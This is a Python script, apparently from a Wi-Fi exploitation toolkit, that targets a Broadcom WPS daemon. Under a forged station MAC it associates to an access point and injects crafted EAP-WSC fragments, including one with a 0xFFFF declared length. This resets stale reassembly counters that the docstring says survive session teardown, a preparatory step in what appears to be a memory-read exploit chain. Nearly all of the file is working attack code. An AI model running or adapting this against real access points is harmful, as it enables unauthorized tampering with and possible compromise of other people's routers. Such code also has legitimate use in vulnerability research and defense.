#!/usr/bin/env python3
"""Zero the daemon's reassembly state before a measurement.

ap_eap_sm.c line 920-922 is the only place total_received/total_bytes_to_recv
are cleared, and it only runs when a reassembly *completes* (final fragment,
no MF). cleanUpSta() does not touch them, so the values survive session teardown
and a cap test leaves total_received=26 behind. Every later copy then starts
12 bytes early.

reset: frag1 (LF|MF) + frag2 (no MF) makes process_frag return WPS_SUCCESS, the
daemon zeroes both fields, then processes the junk message. Silence after the
final fragment is the normal success on this build: the totals are zeroed
before wps_processMsg runs, and the garbage message produces no send. An
EAP-Failure means the totals are zero but the daemon ended the session.
"""
from __future__ import annotations

import argparse
import asyncio
import logging
import sys
from pathlib import Path

sys.path.insert(0, str(Path(__file__).resolve().parent))
from wifit3_wpsplinter import _wsc  # noqa: E402

from wifit3.campaigns.auth_assoc import Association, WlanTransport, build_client_leaving  # noqa: E402
from wifit3.campaigns.probe.broadcom_wps import enter_wps, next_event  # noqa: E402
from wifit3.device.manager import wlan_ifaces  # noqa: E402
from wifit3.dot11 import str_to_mac  # noqa: E402
from wifit3.dot11.wsc import messages as M  # noqa: E402
from wifit3.dot11.wsc.assoc_ie import WPS_REQ_REGISTRAR, wps_assoc_ie  # noqa: E402
from wifit3.models import AccessPoint  # noqa: E402


def describe(ev) -> str:
    if ev is None:
        return "silence"
    if getattr(ev, "leave_frame", 0):
        return f"deauth/disassoc reason {ev.leave_reason}"
    if ev.eap is not None:
        return (f"eap id={ev.eap.eap_id} code={ev.eap.eap_code} "
                f"op=0x{ev.eap.wsc_opcode:02x} attrs={len(ev.eap.raw_wsc_attrs)}")
    return "event"


async def await_request(transport, expected_id: int, wait: float):
    deadline = asyncio.get_running_loop().time() + wait
    while (remaining := deadline - asyncio.get_running_loop().time()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if ev.eap is not None and ev.eap.eap_code == M.EAP_REQUEST \
                and ev.eap.eap_id == (expected_id & 0xFF):
            return ev
    return None


async def await_fack(transport, expected_id: int, wait: float):
    deadline = asyncio.get_running_loop().time() + wait
    while (remaining := deadline - asyncio.get_running_loop().time()) > 0:
        ev = await next_event(transport, min(0.5, remaining))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev
        if ev.eap is not None and ev.eap.eap_code == M.EAP_REQUEST \
                and ev.eap.wsc_opcode == M.WSC_FRAG_ACK and not ev.eap.raw_wsc_attrs \
                and ev.eap.eap_id == (expected_id & 0xFF):
            return ev
    return None


async def await_completion(transport, eap_id: int, wait: float):
    """(event, dropped) for the final fragment sent at ``eap_id``.

    Silence with ``dropped=False`` is success. A FACK retransmitted at
    ``eap_id`` means the final fragment never arrived and must be resent at
    the same id.
    """
    expected = eap_id & 0xFF
    deadline = asyncio.get_running_loop().time() + wait
    request = None
    dropped = False
    settle_deadline = 0.0
    while True:
        now = asyncio.get_running_loop().time()
        if now >= deadline:
            return request, dropped
        timeout = deadline - now
        if request is not None:
            if now >= settle_deadline:
                return request, dropped
            timeout = min(timeout, settle_deadline - now)
        ev = await next_event(transport, min(0.5, timeout))
        if ev is None:
            continue
        if getattr(ev, "leave_frame", 0):
            return ev, dropped
        if ev.eap is None:
            continue
        if ev.eap.eap_code == M.EAP_REQUEST \
                and ev.eap.wsc_opcode == M.WSC_FRAG_ACK \
                and ev.eap.eap_id == expected:
            dropped = True
            continue
        if ev.eap.eap_id != expected:
            continue
        if ev.eap.eap_code == M.EAP_FAILURE:
            return ev, dropped
        if ev.eap.eap_code == M.EAP_REQUEST \
                and ev.eap.wsc_opcode in (M.WSC_START, M.WSC_MSG):
            request = ev
            settle_deadline = asyncio.get_running_loop().time() + 0.15


async def run(args) -> int:
    ifaces = wlan_ifaces()
    if not ifaces:
        print("[-] no supported USB adapter")
        return 1
    iface = ifaces[0]
    try:
        if not await iface.connect():
            print("[-] adapter connect failed")
            return 1
    except Exception as exc:
        print(f"[-] adapter connect failed: {exc}")
        return 1

    ap = AccessPoint(bssid=args.bssid.lower(), ssid=args.ssid, channel=args.channel, wps=True)
    bssid = str_to_mac(ap.bssid)
    await iface.set_channel(ap.channel)
    fake = await iface.set_fake_mac(args.mac or None, bssid)
    if fake is None:
        print("[-] adapter cannot active-monitor")
        return 1
    our_mac = str_to_mac(fake)
    transport = WlanTransport(iface, bssid, our_mac)
    assoc = Association(iface, ap.bssid, ap.ssid or "", ap.channel, our_mac=our_mac,
                        assoc_trailer_ies=wps_assoc_ie(WPS_REQ_REGISTRAR, False),
                        auth_timeout=0.6, assoc_timeout=0.8)
    assoc.start()
    transport.start()

    async def send(payload: bytes) -> None:
        await transport.send_no_wait(M.build_data_frame(bssid, our_mac, bssid, payload))

    try:
        if not await assoc.associate(attempts=2):
            print(f"[-] assoc failed: {assoc.fail_reason}")
            return 1
        _identity_id, wsc_id, early = await enter_wps(transport, send)
        if early is not None:
            print(f"[-] WPS ended early: {describe(early)}")
            return 1
        if wsc_id is None:
            print("[-] no WSC_START")
            return 1
        eap_id = wsc_id
        print(f"[*] WPS entered, eap id {eap_id}")

        for i in range(args.unwedge):
            await send(_wsc(eap_id, b"", opcode=M.WSC_FRAG_ACK))
            ev = await await_request(transport, (eap_id + 1) & 0xFF, args.wait)
            print(f"[*] unwedge FACK {i + 1}/{args.unwedge}: {describe(ev)}")
            if ev is None or ev.eap is None:
                return 1
            eap_id = ev.eap.eap_id

        body = b"\x00" * args.payload
        await send(_wsc(eap_id, body, declared=0xFFFF, mf=True))
        ack = await await_fack(transport, eap_id + 1, args.wait)
        print(f"[*] reset frag1 (MF): {describe(ack)}")
        if ack is None or ack.eap is None:
            print("[-] no FRAG_ACK; daemon may already be wedged or WPS off")
            return 1

        final_id = ack.eap.eap_id
        final = _wsc(final_id, body, mf=False)
        for _ in range(3):
            await send(final)
            done, dropped = await await_completion(transport, final_id, args.wait)
            print(f"[*] reset frag2 (final): {describe(done)}")
            if dropped and done is None:
                continue
            if done is not None and getattr(done, "leave_frame", 0):
                print(f"[?] {describe(done)} after the final fragment; "
                      f"totals not confirmed")
                return 2
            if done is None:
                print("[+] reassembly completed silently; totals zero "
                      "(session spent -- reseed before a read)")
            else:
                print("[+] reassembly completed; totals zero")
            return 0
        print("[-] final fragment dropped on every resend; totals not confirmed")
        return 1
    finally:
        try:
            await iface.send_no_wait(build_client_leaving(bssid, our_mac))
        finally:
            transport.stop()
            assoc.stop()
            try:
                await iface.clear_fake_mac()
            except Exception:
                pass
            try:
                await iface.close()
            except Exception:
                pass


def main() -> int:
    parser = argparse.ArgumentParser(description=__doc__)
    parser.add_argument("bssid")
    parser.add_argument("--ssid", default="")
    parser.add_argument("--channel", type=int, default=6)
    parser.add_argument("--mac", default="", help="reuse a forged STA MAC across runs")
    parser.add_argument("--payload", type=int, default=12)
    parser.add_argument("--unwedge", type=int, default=0,
                        help="FACKs to send first, to drain frag_size below the threshold")
    parser.add_argument("--wait", type=float, default=4.0)
    args = parser.parse_args()
    if args.payload < 12:
        parser.error("--payload must be at least 12 bytes")
    if args.unwedge < 0:
        parser.error("--unwedge must be nonnegative")
    logging.basicConfig(level=logging.INFO, format="%(levelname)s %(name)s: %(message)s")
    return asyncio.run(run(args))


if __name__ == "__main__":
    raise SystemExit(main())
